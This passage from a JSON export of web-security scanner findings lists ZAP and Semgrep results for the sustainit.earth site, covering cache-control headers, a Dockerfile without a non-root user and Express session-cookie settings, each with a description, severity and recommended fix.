            "instances": [
                {
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "cache-control",
                    "attack": "",
                    "evidence": "public,max-age=0,must-revalidate",
                    "otherinfo": ""
                },
                {
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "cache-control",
                    "attack": "",
                    "evidence": "public,max-age=0,must-revalidate",
                    "otherinfo": ""
                },
                {
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "cache-control",
                    "attack": "",
                    "evidence": "public,max-age=0,must-revalidate",
                    "otherinfo": ""
                }
            ]
        },
        "solution": "<p>For secure content, ensure the cache-control HTTP header is set with \"no-cache, no-store, must-revalidate\". If an asset should be cached consider setting the directives \"public, max-age, immutable\".</p>",
        "references": [
            "<p>https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html#web-content-caching</p><p>https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Cache-Control</p><p>https://grayduck.mn/2021/09/13/cache-control-recommendations/</p>"
        ],
        "confidence": null,
        "likelihood": null,
        "scan_date": null,
        "stale": false,
        "impact": null,
        "category": null,
        "subcategory": [],
        "technology": [],
        "fingerprint": null,
        "rawFinding": {
            "pluginid": "10015",
            "alertRef": "10015",
            "alert": "Re-examine Cache-control Directives",
            "name": "Re-examine Cache-control Directives",
            "riskcode": "0",
            "confidence": "1",
            "riskdesc": "Informational (Low)",
            "desc": "<p>The cache-control header has not been set properly or is missing, allowing the browser and proxies to cache content. For static assets like css, js, or image files this might be intended, however, the resources should be reviewed to ensure that no sensitive content will be cached.</p>",
            "instances": [
                {
                    "id": "2",
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "cache-control",
                    "attack": "",
                    "evidence": "public,max-age=0,must-revalidate",
                    "otherinfo": ""
                },
                {
                    "id": "41",
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "cache-control",
                    "attack": "",
                    "evidence": "public,max-age=0,must-revalidate",
                    "otherinfo": ""
                },
                {
                    "id": "19",
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "cache-control",
                    "attack": "",
                    "evidence": "public,max-age=0,must-revalidate",
                    "otherinfo": ""
                }
            ],
            "count": "3",
            "solution": "<p>For secure content, ensure the cache-control HTTP header is set with \"no-cache, no-store, must-revalidate\". If an asset should be cached consider setting the directives \"public, max-age, immutable\".</p>",
            "otherinfo": "",
            "reference": "<p>https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html#web-content-caching</p><p>https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Cache-Control</p><p>https://grayduck.mn/2021/09/13/cache-control-recommendations/</p>",
            "cweid": "525",
            "wascid": "13",
            "sourceid": "1"
        },
        "group_id": "group-2-cache-management",
        "relation_id": null,
        "chain_id": null,
        "stages": "normalized",
        "linkId": null,
        "projectId": "proj123",
        "userId": "user456",
        "scanId": "scan789",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "created_at": {
            "$date": "2025-10-22T01:26:26.285Z"
        },
        "instances": [
            {
                "id": "2",
                "uri": "https://sustainit.earth",
                "method": "GET",
                "param": "cache-control",
                "attack": "",
                "evidence": "public,max-age=0,must-revalidate",
                "otherinfo": ""
            },
            {
                "id": "41",
                "uri": "https://sustainit.earth/robots.txt",
                "method": "GET",
                "param": "cache-control",
                "attack": "",
                "evidence": "public,max-age=0,must-revalidate",
                "otherinfo": ""
            },
            {
                "id": "19",
                "uri": "https://sustainit.earth/sitemap.xml",
                "method": "GET",
                "param": "cache-control",
                "attack": "",
                "evidence": "public,max-age=0,must-revalidate",
                "otherinfo": ""
            }
        ]
    },
    {
        "_id": {
            "$oid": "68f7e56afe2116fec6627e05"
        },
        "id": "42b9f70c-03cd-489f-b62e-b14b19686cdf",
        "scanner": "zap",
        "title": "Storable and Cacheable Content",
        "description": "<p>The response contents are storable by caching components such as proxy servers, and may be retrieved directly from the cache, rather than from the origin server by the caching servers, in response to similar requests from other users. If the response data is sensitive, personal or user-specific, this may result in sensitive information being leaked. In some cases, this may even result in a user gaining complete control of the session of another user, depending on the configuration of the caching components in use in their environment. This is primarily an issue where \"shared\" caching servers such as \"proxy\" caches are configured on the local network. This configuration is typically found in corporate or educational environments, for instance.</p>",
        "english_title": "Storable and Cacheable Sensitive Content",
        "english_description": "The response content is storable by caching components (e.g., proxy servers) and can be retrieved directly from the cache without re-validation from the origin server. If this content is sensitive, personal, or user-specific, it creates a risk of information leakage to other users who might access the cached response. This could potentially lead to session hijacking or unauthorized access to sensitive data in environments utilizing shared caching infrastructure.",
        "severity": "MEDIUM",
        "rationale": "Storable content in cache, risking sensitive data leakage or session hijacking.",
        "cwe": [
            "524"
        ],
        "owasp": [],
        "file": null,
        "url": "https://sustainit.earth",
        "location": {
            "start": null,
            "end": null,
            "instances": [
                {
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
                },
                {
                    "uri": "https://sustainit.earth/assets/index-BeHiyF4C.css",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
                },
                {
                    "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
                },
                {
                    "uri": "https://sustainit.earth/favicon.ico",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
                },
                {
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
                },
                {
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
                },
                {
                    "uri": "https://sustainit.earth/sustainit.svg",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
                }
            ]
        },
        "solution": "<p>Validate that the response does not contain sensitive, personal or user-specific information. If it does, consider the use of the following HTTP response headers, to limit, or prevent the content being stored and retrieved from the cache by another user:</p><p>Cache-Control: no-cache, no-store, must-revalidate, private</p><p>Pragma: no-cache</p><p>Expires: 0</p><p>This configuration directs both HTTP 1.0 and HTTP 1.1 compliant caching servers to not store the response, and to not retrieve the response (without validation) from the cache, in response to a similar request.</p>",
        "references": [
            "<p>https://datatracker.ietf.org/doc/html/rfc7234</p><p>https://datatracker.ietf.org/doc/html/rfc7231</p><p>https://www.w3.org/Protocols/rfc2616/rfc2616-sec13.html</p>"
        ],
        "confidence": null,
        "likelihood": null,
        "scan_date": null,
        "stale": false,
        "impact": null,
        "category": null,
        "subcategory": [],
        "technology": [],
        "fingerprint": null,
        "rawFinding": {
            "pluginid": "10049",
            "alertRef": "10049",
            "alert": "Storable and Cacheable Content",
            "name": "Storable and Cacheable Content",
            "riskcode": "0",
            "confidence": "2",
            "riskdesc": "Informational (Medium)",
            "desc": "<p>The response contents are storable by caching components such as proxy servers, and may be retrieved directly from the cache, rather than from the origin server by the caching servers, in response to similar requests from other users. If the response data is sensitive, personal or user-specific, this may result in sensitive information being leaked. In some cases, this may even result in a user gaining complete control of the session of another user, depending on the configuration of the caching components in use in their environment. This is primarily an issue where \"shared\" caching servers such as \"proxy\" caches are configured on the local network. This configuration is typically found in corporate or educational environments, for instance.</p>",
            "instances": [
                {
                    "id": "12",
                    "uri": "https://sustainit.earth",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
                },
                {
                    "id": "54",
                    "uri": "https://sustainit.earth/assets/index-BeHiyF4C.css",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
                },
                {
                    "id": "64",
                    "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
                },
                {
                    "id": "32",
                    "uri": "https://sustainit.earth/favicon.ico",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
                },
                {
                    "id": "46",
                    "uri": "https://sustainit.earth/robots.txt",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
                },
                {
                    "id": "34",
                    "uri": "https://sustainit.earth/sitemap.xml",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
                },
                {
                    "id": "62",
                    "uri": "https://sustainit.earth/sustainit.svg",
                    "method": "GET",
                    "param": "",
                    "attack": "",
                    "evidence": "",
                    "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
                }
            ],
            "count": "7",
            "solution": "<p>Validate that the response does not contain sensitive, personal or user-specific information. If it does, consider the use of the following HTTP response headers, to limit, or prevent the content being stored and retrieved from the cache by another user:</p><p>Cache-Control: no-cache, no-store, must-revalidate, private</p><p>Pragma: no-cache</p><p>Expires: 0</p><p>This configuration directs both HTTP 1.0 and HTTP 1.1 compliant caching servers to not store the response, and to not retrieve the response (without validation) from the cache, in response to a similar request.</p>",
            "otherinfo": "<p>The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives.</p>",
            "reference": "<p>https://datatracker.ietf.org/doc/html/rfc7234</p><p>https://datatracker.ietf.org/doc/html/rfc7231</p><p>https://www.w3.org/Protocols/rfc2616/rfc2616-sec13.html</p>",
            "cweid": "524",
            "wascid": "13",
            "sourceid": "1"
        },
        "group_id": "group-2-cache-management",
        "relation_id": null,
        "chain_id": null,
        "stages": "normalized",
        "linkId": null,
        "projectId": "proj123",
        "userId": "user456",
        "scanId": "scan789",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "created_at": {
            "$date": "2025-10-22T01:26:26.285Z"
        },
        "instances": [
            {
                "id": "12",
                "uri": "https://sustainit.earth",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "",
                "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
            },
            {
                "id": "54",
                "uri": "https://sustainit.earth/assets/index-BeHiyF4C.css",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "",
                "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
            },
            {
                "id": "64",
                "uri": "https://sustainit.earth/assets/index-CLp5wW0L.js",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "",
                "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
            },
            {
                "id": "32",
                "uri": "https://sustainit.earth/favicon.ico",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "",
                "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
            },
            {
                "id": "46",
                "uri": "https://sustainit.earth/robots.txt",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "",
                "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
            },
            {
                "id": "34",
                "uri": "https://sustainit.earth/sitemap.xml",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "",
                "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
            },
            {
                "id": "62",
                "uri": "https://sustainit.earth/sustainit.svg",
                "method": "GET",
                "param": "",
                "attack": "",
                "evidence": "",
                "otherinfo": "The response is stale, and stale responses are not configured to be re-validated or blocked, using the 'must-revalidate', 'proxy-revalidate', 's-maxage', or 'max-age' response 'Cache-Control' directives."
            }
        ]
    },
    {
        "_id": {
            "$oid": "68f7e56afe2116fec6627e06"
        },
        "id": "d4771b89-6dc6-4a6c-8aa5-b4d2a2f57ae3",
        "scanner": "semgrep",
        "title": "dockerfile.security.missing-user.missing-user",
        "description": "By not specifying a USER, a program in the container may run as 'root'. This is a security hazard. If an attacker can control a process running as root, they may have control over the container. Ensure that the last USER in a Dockerfile is a USER other than 'root'.",
        "english_title": "Dockerfile Missing Non-Root User Specification",
        "english_description": "The Dockerfile does not explicitly define a non-root user. This allows processes within the container to run with 'root' privileges by default, which is a significant security risk. If an attacker compromises a process running as root, they could gain full control over the container and potentially impact the host system.",
        "severity": "CRITICAL",
        "rationale": "Dockerfile allows processes to run as root, posing a critical security risk if compromised.",
        "cwe": [
            "CWE-250: Execution with Unnecessary Privileges"
        ],
        "owasp": [
            "A04:2021 - Insecure Design"
        ],
        "file": "/tmp/sast-job-6043953f-ffe2-4046-bb60-5a7e6957cd02/Dockerfile",
        "url": null,
        "location": {
            "start": {
                "line": 32,
                "col": 1,
                "offset": 589
            },
            "end": {
                "line": 32,
                "col": 21,
                "offset": 609
            },
            "instances": []
        },
        "solution": "USER non-root\nCMD [\"npm\", \"start\"]",
        "references": [
            "https://owasp.org/Top10/A04_2021-Insecure_Design"
        ],
        "confidence": "MEDIUM",
        "likelihood": "LOW",
        "scan_date": null,
        "stale": false,
        "impact": "CRITICAL",
        "category": "Configuration",
        "subcategory": [
            "Container Security",
            "Privilege Management"
        ],
        "technology": [],
        "fingerprint": null,
        "rawFinding": {
            "check_id": "dockerfile.security.missing-user.missing-user",
            "path": "/tmp/sast-job-6043953f-ffe2-4046-bb60-5a7e6957cd02/Dockerfile",
            "start": {
                "line": 32,
                "col": 1,
                "offset": 589
            },
            "end": {
                "line": 32,
                "col": 21,
                "offset": 609
            },
            "extra": {
                "message": "By not specifying a USER, a program in the container may run as 'root'. This is a security hazard. If an attacker can control a process running as root, they may have control over the container. Ensure that the last USER in a Dockerfile is a USER other than 'root'.",
                "fix": "USER non-root\nCMD [\"npm\", \"start\"]",
                "metadata": {
                    "cwe": [
                        "CWE-250: Execution with Unnecessary Privileges"
                    ],
                    "category": "security",
                    "technology": [
                        "dockerfile"
                    ],
                    "confidence": "MEDIUM",
                    "owasp": [
                        "A04:2021 - Insecure Design"
                    ],
                    "references": [
                        "https://owasp.org/Top10/A04_2021-Insecure_Design"
                    ],
                    "subcategory": [
                        "audit"
                    ],
                    "likelihood": "LOW",
                    "impact": "MEDIUM",
                    "license": "Semgrep Rules License v1.0. For more details, visit semgrep.dev/legal/rules-license",
                    "vulnerability_class": [
                        "Improper Authorization"
                    ],
                    "source": "https://semgrep.dev/r/dockerfile.security.missing-user.missing-user",
                    "shortlink": "https://sg.run/Gbvn"
                },
                "severity": "ERROR",
                "fingerprint": "requires login",
                "lines": "requires login",
                "validation_state": "NO_VALIDATOR",
                "engine_kind": "OSS"
            }
        },
        "group_id": "group-4-other-issues",
        "relation_id": null,
        "chain_id": null,
        "stages": "normalized",
        "linkId": null,
        "projectId": "proj123",
        "userId": "user456",
        "scanId": "scan789",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "created_at": {
            "$date": "2025-10-22T01:26:26.286Z"
        }
    },
    {
        "_id": {
            "$oid": "68f7e56afe2116fec6627e07"
        },
        "id": "123bcae3-f800-4554-afda-01d0e84780e9",
        "scanner": "semgrep",
        "title": "javascript.express.security.audit.express-cookie-settings.express-cookie-session-default-name",
        "description": "Don’t use the default session cookie name Using the default session cookie name can open your app to attacks. The security issue posed is similar to X-Powered-By: a potential attacker can use it to fingerprint the server and target attacks accordingly.",
        "english_title": "Express.js Application Using Default Session Cookie Name",
        "english_description": "The Express.js application is configured to use the default session cookie name. This practice can make the application vulnerable to various attacks, similar to disclosing server technology via an `X-Powered-By` header. An attacker could use this default name to fingerprint the server, identify known vulnerabilities associated with the default configuration, and tailor more effective attacks.",
        "severity": "MEDIUM",
        "rationale": "Default Express session cookie name allows server fingerprinting and targeted attacks.",
        "cwe": [
            "CWE-522: Insufficiently Protected Credentials"
        ],
        "owasp": [
            "A02:2017 - Broken Authentication",
            "A04:2021 - Insecure Design"
        ],
        "file": "/tmp/sast-job-6043953f-ffe2-4046-bb60-5a7e6957cd02/server.js",
        "url": null,
        "location": {
            "start": {
                "line": 24,
                "col": 9,
                "offset": 641
            },
            "end": {
                "line": 28,
                "col": 3,
                "offset": 735
            },
            "instances": []
        },
        "solution": null,
        "references": [
            "https://owasp.org/Top10/A04_2021-Insecure_Design"
        ],
        "confidence": "MEDIUM",
        "likelihood": "HIGH",
        "scan_date": null,
        "stale": false,
        "impact": "LOW",
        "category": "Authentication",
        "subcategory": [
            "Information Disclosure",
            "Session Management"
        ],
        "technology": [],
        "fingerprint": null,
        "rawFinding": {
            "check_id": "javascript.express.security.audit.express-cookie-settings.express-cookie-session-default-name",
            "path": "/tmp/sast-job-6043953f-ffe2-4046-bb60-5a7e6957cd02/server.js",
            "start": {
                "line": 24,
                "col": 9,
                "offset": 641
            },
            "end": {
                "line": 28,
                "col": 3,
                "offset": 735
            },
            "extra": {
                "message": "Don’t use the default session cookie name Using the default session cookie name can open your app to attacks. The security issue posed is similar to X-Powered-By: a potential attacker can use it to fingerprint the server and target attacks accordingly.",
                "metadata": {
                    "cwe": [
                        "CWE-522: Insufficiently Protected Credentials"
                    ],
                    "owasp": [
                        "A02:2017 - Broken Authentication",
                        "A04:2021 - Insecure Design"
                    ],
                    "source-rule-url": "https://expressjs.com/en/advanced/best-practice-security.html",
                    "category": "security",
                    "technology": [
                        "express"
                    ],
                    "cwe2021-top25": true,
                    "subcategory": [
                        "vuln"
                    ],
                    "likelihood": "HIGH",
                    "impact": "LOW",
                    "confidence": "MEDIUM",
                    "references": [
                        "https://owasp.org/Top10/A04_2021-Insecure_Design"
                    ],
                    "license": "Semgrep Rules License v1.0. For more details, visit semgrep.dev/legal/rules-license",
                    "vulnerability_class": [
                        "Cryptographic Issues"
                    ],
                    "source": "https://semgrep.dev/r/javascript.express.security.audit.express-cookie-settings.express-cookie-session-default-name",
                    "shortlink": "https://sg.run/1Z5x"
                },
                "severity": "WARNING",
                "fingerprint": "requires login",
                "lines": "requires login",
                "validation_state": "NO_VALIDATOR",
                "engine_kind": "OSS"
            }
        },
        "group_id": "group-3-express-session-config",
        "relation_id": null,
        "chain_id": null,
        "stages": "normalized",
        "linkId": null,
        "projectId": "proj123",
        "userId": "user456",
        "scanId": "scan789",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "created_at": {
            "$date": "2025-10-22T01:26:26.286Z"
        }
    },
    {
        "_id": {
            "$oid": "68f7e56afe2116fec6627e08"
        },
        "id": "e22b5f57-6009-415b-b384-ec0e7d5634f0",
        "scanner": "semgrep",
        "title": "javascript.express.security.audit.express-cookie-settings.express-cookie-session-no-domain",
        "description": "Default session middleware settings: `domain` not set. It indicates the domain of the cookie; use it to compare against the domain of the server in which the URL is being requested. If they match, then check the path attribute next.",
        "english_title": "Express.js Session Cookie Missing Domain Attribute",
        "english_description": "The Express.js session middleware is configured without explicitly setting the `domain` attribute for session cookies. The `domain` attribute is crucial for defining which domains can receive the cookie. Without it, the cookie might be sent to unintended subdomains or other domains, potentially leading to session fixation, session hijacking, or other cookie-related attacks if not properly managed by the browser's default behavior.",
        "severity": "MEDIUM",
        "rationale": "Express session cookie lacks domain attribute, risking exposure to unintended domains.",
        "cwe": [
            "CWE-522: Insufficiently Protected Credentials"
        ],
        "owasp": [
            "A02:2017 - Broken Authentication",
            "A04:2021 - Insecure Design"
        ],
        "file": "/tmp/sast-job-6043953f-ffe2-4046-bb60-5a7e6957cd02/server.js",
        "url": null,
        "location": {
            "start": {
                "line": 24,
                "col": 9,
                "offset": 641
            },
            "end": {
                "line": 28,
                "col": 3,
                "offset": 735
            },
            "instances": []
        },
        "solution": null,
        "references": [
            "https://owasp.org/Top10/A04_2021-Insecure_Design"
        ],
        "confidence": "MEDIUM",
        "likelihood": "HIGH",
        "scan_date": null,
        "stale": false,
        "impact": "MEDIUM",
        "category": "Authentication",
        "subcategory": [
            "Session Management",
            "Cookie Security"
        ],
        "technology": [],
        "fingerprint": null,
        "rawFinding": {
            "check_id": "javascript.express.security.audit.express-cookie-settings.express-cookie-session-no-domain",
            "path": "/tmp/sast-job-6043953f-ffe2-4046-bb60-5a7e6957cd02/server.js",
            "start": {
                "line": 24,
                "col": 9,
                "offset": 641
            },
            "end": {
                "line": 28,
                "col": 3,
                "offset": 735
            },
            "extra": {
                "message": "Default session middleware settings: `domain` not set. It indicates the domain of the cookie; use it to compare against the domain of the server in which the URL is being requested. If they match, then check the path attribute next.",
                "metadata": {
                    "cwe": [
                        "CWE-522: Insufficiently Protected Credentials"
                    ],
                    "owasp": [
                        "A02:2017 - Broken Authentication",
                        "A04:2021 - Insecure Design"
                    ],
                    "source-rule-url": "https://expressjs.com/en/advanced/best-practice-security.html",
                    "category": "security",
                    "technology": [
                        "express"
                    ],
                    "cwe2021-top25": true,
                    "subcategory": [
                        "vuln"
                    ],
                    "likelihood": "HIGH",
                    "impact": "LOW",
                    "confidence": "MEDIUM",
                    "references": [
                        "https://owasp.org/Top10/A04_2021-Insecure_Design"
                    ],
                    "license": "Semgrep Rules License v1.0. For more details, visit semgrep.dev/legal/rules-license",
                    "vulnerability_class": [
                        "Cryptographic Issues"
                    ],
                    "source": "https://semgrep.dev/r/javascript.express.security.audit.express-cookie-settings.express-cookie-session-no-domain",
                    "shortlink": "https://sg.run/rd41"
                },
                "severity": "WARNING",
                "fingerprint": "requires login",
                "lines": "requires login",
                "validation_state": "NO_VALIDATOR",
                "engine_kind": "OSS"
            }
        },
        "group_id": "group-3-express-session-config",
        "relation_id": null,
        "chain_id": null,
        "stages": "normalized",
        "linkId": null,
        "projectId": "proj123",
        "userId": "user456",
        "scanId": "scan789",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "created_at": {
            "$date": "2025-10-22T01:26:26.286Z"
        }
    },
    {
        "_id": {
            "$oid": "68f7e56afe2116fec6627e09"
        },
        "id": "1a7b38b9-1237-413e-9186-56d10444a8d4",
        "scanner": "semgrep",
        "title": "javascript.express.security.audit.express-cookie-settings.express-cookie-session-no-expires",
        "description": "Default session middleware settings: `expires` not set. Use it to set expiration date for persistent cookies.",
        "english_title": "Express.js Session Cookie Missing Expiration Setting",
        "english_description": "The Express.js session middleware is configured without explicitly setting an `expires` date for session cookies. Without an expiration date, these cookies are typically treated as \"session cookies\" that expire when the browser is closed. However, for persistent cookies, the lack of an `expires` attribute means the session might persist indefinitely or rely on browser-specific defaults, which can lead to extended session validity and increased risk of session hijacking if the cookie is compromised.",
        "severity": "MEDIUM",
        "rationale": "Express session cookie lacks expiration, potentially leading to extended session validity.",
        "cwe": [
            "CWE-522: Insufficiently Protected Credentials"
        ],
        "owasp": [
            "A02:2017 - Broken Authentication",
            "A04:2021 - Insecure Design"
        ],
        "file": "/tmp/sast-job-6043953f-ffe2-4046-bb60-5a7e6957cd02/server.js",
        "url": null,
        "location": {
            "start": {
                "line": 24,
                "col": 9,
                "offset": 641
            },
            "end": {
                "line": 28,
                "col": 3,
                "offset": 735
            },
            "instances": []
        },
        "solution": null,
        "references": [
            "https://owasp.org/Top10/A04_2021-Insecure_Design"
        ],
        "confidence": "MEDIUM",
        "likelihood": "HIGH",
        "scan_date": null,
        "stale": false,
        "impact": "MEDIUM",
        "category": "Authentication",
        "subcategory": [
            "Session Management",
            "Cookie Security"
        ],
        "technology": [],
        "fingerprint": null,
        "rawFinding": {
            "check_id": "javascript.express.security.audit.express-cookie-settings.express-cookie-session-no-expires",
            "path": "/tmp/sast-job-6043953f-ffe2-4046-bb60-5a7e6957cd02/server.js",
            "start": {
                "line": 24,
                "col": 9,
                "offset": 641
            },
            "end": {
                "line": 28,
                "col": 3,
                "offset": 735
            },
            "extra": {
                "message": "Default session middleware settings: `expires` not set. Use it to set expiration date for persistent cookies.",
                "metadata": {
                    "cwe": [
                        "CWE-522: Insufficiently Protected Credentials"
                    ],
                    "owasp": [
                        "A02:2017 - Broken Authentication",
                        "A04:2021 - Insecure Design"
                    ],
                    "source-rule-url": "https://expressjs.com/en/advanced/best-practice-security.html",
                    "category": "security",
                    "technology": [
                        "express"
                    ],
                    "cwe2021-top25": true,
                    "subcategory": [
                        "vuln"
                    ],
                    "likelihood": "HIGH",
                    "impact": "LOW",
                    "confidence": "MEDIUM",
                    "references": [
                        "https://owasp.org/Top10/A04_2021-Insecure_Design"
                    ],
                    "license": "Semgrep Rules License v1.0. For more details, visit semgrep.dev/legal/rules-license",
                    "vulnerability_class": [
                        "Cryptographic Issues"
                    ],
                    "source": "https://semgrep.dev/r/javascript.express.security.audit.express-cookie-settings.express-cookie-session-no-expires",
                    "shortlink": "https://sg.run/N4eG"
                },
                "severity": "WARNING",
                "fingerprint": "requires login",
                "lines": "requires login",
                "validation_state": "NO_VALIDATOR",
                "engine_kind": "OSS"
            }
        },
        "group_id": "group-3-express-session-config",
        "relation_id": null,
        "chain_id": null,
        "stages": "normalized",
        "linkId": null,
        "projectId": "proj123",
        "userId": "user456",
        "scanId": "scan789",
        "session_id": "a608db4b-db87-4930-89f1-9b4e31655494",
        "created_at": {
            "$date": "2025-10-22T01:26:26.286Z"
        }
    },
    {
        "_id": {
            "$oid": "68f7e56afe2116fec6627e0a"
        },
        "id": "a0688a9f-4e58-4285-ba04-862271b0a203",
        "scanner": "semgrep",
        "title": "javascript.express.security.audit.express-cookie-settings.express-cookie-session-no-httponly",
        "description": "Default session middleware settings: `httpOnly` not set. It ensures the cookie is sent only over HTTP(S), not client JavaScript, helping to protect against cross-site scripting attacks.",
        "english_title": "Express.js Session Cookie Missing HttpOnly Flag",
        "english_description": "The Express.js session middleware is configured without setting the `httpOnly` flag for session cookies. When `httpOnly` is not set, client-side JavaScript can access the cookie. This significantly increases the risk of session hijacking via Cross-Site Scripting (XSS) attacks, as an attacker could steal the session cookie and impersonate the user.",
        "severity": "HIGH",
        "rationale": "Express session cookie lacks HttpOnly flag, making it vulnerable to XSS-based session hijacking.",
        "cwe": [
            "CWE-522: Insufficiently Protected Credentials"
        ],
        "owasp": [
            "A02:2017 - Broken Authentication",
            "A04:2021 - Insecure Design"
        ],
        "file": "/tmp/sast-job-6043953f-ffe2-4046-bb60-5a7e6957cd02/server.js",
        "url": null,
        "location": {
            "start": {
                "line": 24,
                "col": 9,
                "offset": 641
            },
            "end": {
                "line": 28,
                "col": 3,
                "offset": 735
            },
            "instances": []
        },
        "solution": null,
        "references": [
            "https://owasp.org/Top10/A04_2021-Insecure_Design"
        ],
        "confidence": "MEDIUM",
        "likelihood": "HIGH",
        "scan_date": null,
        "stale": false,
        "impact": "HIGH",
        "category": "Authentication",
        "subcategory": [
            "Session Management",
            "Cross-Site Scripting (XSS)",
            "Cookie Security"
        ],
        "technology": [],
        "fingerprint": null,
        "rawFinding": {
            "check_id": "javascript.express.security.audit.express-cookie-settings.express-cookie-session-no-httponly",
            "path": "/tmp/sast-job-6043953f-ffe2-4046-bb60-5a7e6957cd02/server.js",
            "start": {
                "line": 24,
                "col": 9,
                "offset": 641
            },
            "end": {
                "line": 28,
                "col": 3,
                "offset": 735
            },
            "extra": {
                "message": "Default session middleware settings: `httpOnly` not set. It ensures the cookie is sent only over HTTP(S), not client JavaScript, helping to protect against cross-site scripting attacks.",
                "metadata": {
                    "cwe": [
                        "CWE-522: Insufficiently Protected Credentials"
                    ],
                    "owasp": [
